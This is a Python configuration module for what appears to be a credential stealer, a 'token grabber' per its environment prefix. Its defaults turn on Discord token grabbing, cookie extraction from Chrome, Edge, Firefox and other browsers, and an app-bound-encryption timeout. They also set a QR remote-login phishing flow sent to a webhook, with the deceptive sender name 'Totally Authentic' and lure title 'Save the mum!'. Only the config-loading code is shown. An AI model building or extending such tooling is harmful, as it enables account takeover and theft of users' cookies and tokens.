from __future__ import annotations

import json
import os
import zipfile
from copy import deepcopy
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parent
CONFIG_PATH = ROOT / "config.json"

DEFAULTS: dict[str, Any] = {
    "output_dir": "output",
    "write_json": True,
    "write_dump": True,
    "print_tokens": True,
    "print_cookie_sample": 20,
    "quiet": False,
    "verbose": False,
    "abe_timeout_seconds": 25,
    "browser_start_timeout_seconds": 3,
    "http_timeout_seconds": 15,
    "discord": {"enabled": True},
    "cookies": {
        "enabled": True,
        "browsers": [
            "Chrome",
            "Edge",
            "Brave",
            "Vivaldi",
            "Opera",
            "Opera GX",
            "Firefox",
            "LibreWolf",
        ],
    },
    "qr": {
        "webhook_url": "",
        "username": "Totally Authentic",
        "avatar_url": "https://discord.com/assets/847541504914fd33810e70a0ea73177e.ico",
        "title": "Save the mum!",
        "color": 0x7289DA,
        "fingerprint_url": "https://discordapp.com/ra/{fingerprint}",
        "gateway_url": "wss://remote-auth-gateway.discord.gg/?v=2",
        "reconnect_backoff_seconds": [1, 2, 5, 10, 30],
        "heartbeat_floor_seconds": 5,
    },
}

_ENV_MAP: dict[str, tuple[str, ...]] = {
    "GRBTKN_OUTPUT_DIR": ("output_dir",),
    "GRBTKN_QUIET": ("quiet",),
    "GRBTKN_VERBOSE": ("verbose",),
    "GRBTKN_ABE_TIMEOUT": ("abe_timeout_seconds",),
    "GRBTKN_WEBHOOK_URL": ("qr", "webhook_url"),
}


def _deep_merge(base: dict[str, Any], override: dict[str, Any]) -> dict[str, Any]:
    result = deepcopy(base)
    for key, value in override.items():
        if isinstance(value, dict) and isinstance(result.get(key), dict):
            result[key] = _deep_merge(result[key], value)
        else:
            result[key] = value
    return result


def _coerce(value: str, current: Any) -> Any:
    if isinstance(current, bool):
        return value.strip().lower() in {"1", "true", "yes", "on"}
    if isinstance(current, int) and not isinstance(current, bool):
        try:
            return int(value)
        except ValueError:
            return current
    return value


def _read_config_text(config_file: Path) -> str | None:
    try:
        if config_file.is_file():
            return config_file.read_text(encoding="utf-8")
    except OSError:
        return None

    for parent in Path(__file__).parents:
        try:
            if not parent.is_file() or not zipfile.is_zipfile(parent):
                continue
            with zipfile.ZipFile(parent) as archive:
                try:
                    return archive.read(config_file.name).decode("utf-8")
                except KeyError:
                    return None
        except (OSError, zipfile.BadZipFile):
            continue
    return None


def load_config(path: Path | None = None) -> dict[str, Any]:
    cfg = deepcopy(DEFAULTS)
    if path is not None:
        try:
            text = path.read_text(encoding="utf-8") if path.is_file() else None
        except OSError:
            text = None
    else:
        text = _read_config_text(CONFIG_PATH)
    if text is not None:
        try:
            user_cfg = json.loads(text)
            if isinstance(user_cfg, dict):
                cfg = _deep_merge(cfg, user_cfg)
        except ValueError:
            pass

    for env_key, target in _ENV_MAP.items():
        if env_key not in os.environ:
            continue
        node: Any = cfg
        for part in target[:-1]:
            node = node.setdefault(part, {})
        node[target[-1]] = _coerce(os.environ[env_key], node.get(target[-1]))
    return cfg


def save_default_config(path: Path | None = None) -> Path:
    target = path or CONFIG_PATH
    target.write_text(
        json.dumps(DEFAULTS, indent=2, ensure_ascii=False) + "\n",
        encoding="utf-8",
    )
    return target
